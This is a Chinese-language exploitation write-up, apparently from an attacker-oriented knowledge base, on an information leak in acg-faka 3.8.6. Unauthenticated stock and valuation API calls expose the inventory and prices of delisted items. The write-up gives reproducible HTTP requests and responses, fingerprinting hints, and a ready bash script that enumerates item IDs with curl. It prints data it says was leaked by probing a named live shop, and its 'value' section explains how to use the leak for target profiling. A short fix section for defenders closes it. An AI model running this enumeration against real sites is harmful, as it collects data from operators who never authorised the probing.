# acg-faka 3.8.6：已下架商品的库存/价格仍可匿名读取

## 0. 适用面与指纹

- 组件：acg-faka（异次元发卡）3.8.6，PHP。
- 路由：`/user/api/<Controller>/<action>`，action 驼峰（`stock` / `valuation` / `card` / `commodity` / `query`）。
- 响应信封：`{"code":200,"data":{...}}`，失败 `{"code":0,"msg":"..."}`。
- 指纹：`Set-Cookie: ACG-SHOP=...`；后台 `/user/authentication/login`；静态资源 `hc-*` 主题；
  查单页 `/user/index/query`。
- 注意：`/user/api/index/*` 在设计上就允许匿名（UserVisitor），因此「匿名可调」本身不是漏洞点。
  本条漏洞点是 **stock/valuation 没有复用上架状态（status/hide）判断**。

## 1. 根因（源码级）

上游 lizhipay/acg-faka 3.8.6：

| 位置 | 是否有 status!=1 拒绝 |
|---|---|
| `app/Controller/User/Api/Index.php` `stock()` | 无，只判商品行存在 |
| `app/Service/Bind/Order.php:192` `valuation()` | 无 |
| `app/Controller/User/Api/Index.php` `card()` | 有（「该商品暂未上架」） |
| `app/Service/Bind/Order.php:684` `trade()` | 有（「当前商品已停售」） |

结果：同一 item_id 在前端读库存/报价时照常返回，用户在商品页/下单时才被拒。
即「接口层的可见性」与「业务层的可售性」不一致。

## 2. 复现步骤

### 2.1 读已下架商品的精确库存

```http
POST /user/api/index/stock HTTP/1.1
Host: TARGET
Content-Type: application/x-www-form-urlencoded
Referer: https://TARGET/

item_id=2&num=1
```

```json
HTTP/1.1 200 OK
{"code":200,"data":{"stock":"1141","stock_state":4}}
```

### 2.2 用 card 证明该商品已下架

```http
POST /user/api/index/card HTTP/1.1
Host: TARGET
Content-Type: application/x-www-form-urlencoded

item_id=2&page=1&limit=10
```

```json
{"code":0,"msg":"该商品暂未上架"}
```

### 2.3 读已下架商品的价格

```http
POST /user/api/index/valuation HTTP/1.1
Host: TARGET
Content-Type: application/x-www-form-urlencoded

item_id=46&num=1
```

```json
{"code":200,"data":{"price":"50.00"}}
```

### 2.4 排除「运营方故意保留可售」

```http
POST /user/api/order/trade HTTP/1.1
Host: TARGET
Content-Type: application/x-www-form-urlencoded
Origin: https://TARGET
Referer: https://TARGET/

item_id=46&num=1&pay_id=17&contact=probe@example.invalid
```

```json
{"code":0,"msg":"当前商品已停售"}
```

### 2.5 枚举脚本

```bash
#!/usr/bin/env bash
# 用法: ./offline_stock_enum.sh https://TARGET 1 200
B=${1%/}; S=${2:-1}; E=${3:-200}
: > offline_items.tsv
for id in $(seq "$S" "$E"); do
  st=$(curl -s -m 10 -X POST "$B/user/api/index/stock" \
        -H 'Content-Type: application/x-www-form-urlencoded' \
        --data "item_id=$id&num=1")
  case "$st" in
    *'"code":200'*)
      pr=$(curl -s -m 10 -X POST "$B/user/api/index/valuation" \
            -H 'Content-Type: application/x-www-form-urlencoded' \
            --data "item_id=$id&num=1" | sed -n 's/.*"price":"\([^"]*\)".*/\1/p')
      stock=$(printf '%s' "$st" | sed -n 's/.*"stock":"\([^"]*\)".*/\1/p')
      card=$(curl -s -m 10 -X POST "$B/user/api/index/card" \
            -H 'Content-Type: application/x-www-form-urlencoded' \
            --data "item_id=$id&page=1&limit=1")
      off="on_sale"; case "$card" in *暂未上架*) off="offline";; esac
      printf '%s\t%s\t%s\t%s\n' "$id" "$stock" "$pr" "$off" >> offline_items.tsv ;;
  esac
  sleep 0.3
done
column -t -s $'\t' offline_items.tsv
```

## 3. 判据

| 观察 | 结论 |
|---|---|
| stock / valuation 返回 code=200 且有数字 | 商品行存在，接口未拦 |
| 同 item 的 card 返回「该商品暂未上架」 | 商品已下架，stock/valuation 的返回属越权暴露 |
| trade 返回「当前商品已停售」 | 不可购买，排除「保留可售」解释 |
| item_id=9999 两侧均返回「商品不存在」 | 阴性对照，证明命中取决于行存在而非参数被忽略 |

实测泄露样本（holy-card.com，2026-11-09，全部为已下架商品）：

```
item_id  stock   price
2        1141    2.80
17       786     3.00
20       858     2.80
46       191     50.00
15       169     2.80
23       82      8.00
69       46      1198.00
11       31      115.00
合计     3344
```

## 4. 价值与后续动作

1. 历史 SKU 面：每个 item_id + price 就是一条曾经上架的产品线（额度/质保/渠道档），
   可推断账号池品类与定价梯度，为「在售商品里挑取货价值最高的档」提供对照。
2. 库存规模：stock 是未售出的可发数量；下架商品仍有数百到上千条库存，说明账号池是长期
   囤积的、运营方只做前端下架（软删除），后端数据未清理。
3. 指纹判定：同时出现「库存/价格可读」+「card/trade 拒绝」是 acg-faka 未修
   status 校验的一个稳定特征，可用于区分「真的没商品」与「商品被下架」。
4. 不可购买性必须自己验证（trade 返回停售）——不要把这些库存当成能直接下单取货的量。

## 5. 与相邻知识条目的分工

- `faka-user-api-stock-endpoint-inventory-hidden-bypass-stock-r`（id=1124）：
  讲 `inventory_hidden=1` 时前台只显示文案标签、但 stock 仍回 `stock_raw` 精确数；
  核心是「展示层隐藏被绕过」。
- 本条：讲 `status!=1` 的下架商品仍能被 stock/valuation 读到；
  核心是「业务可售性未在读取接口校验」，并额外覆盖 valuation 价格。
- 两者可同时成立；遇到目标先看 commodity 里的 `inventory_hidden` 与 card 的「暂未上架」，
  分别判定。

## 6. 修复建议（给防守方）

stock() / valuation() 里补与 card()/trade() 相同的 `status == 1`（及 `hide == 0`）判断，
且下架商品统一返回「商品不存在」，避免通过错误文案差异反推商品是否存在。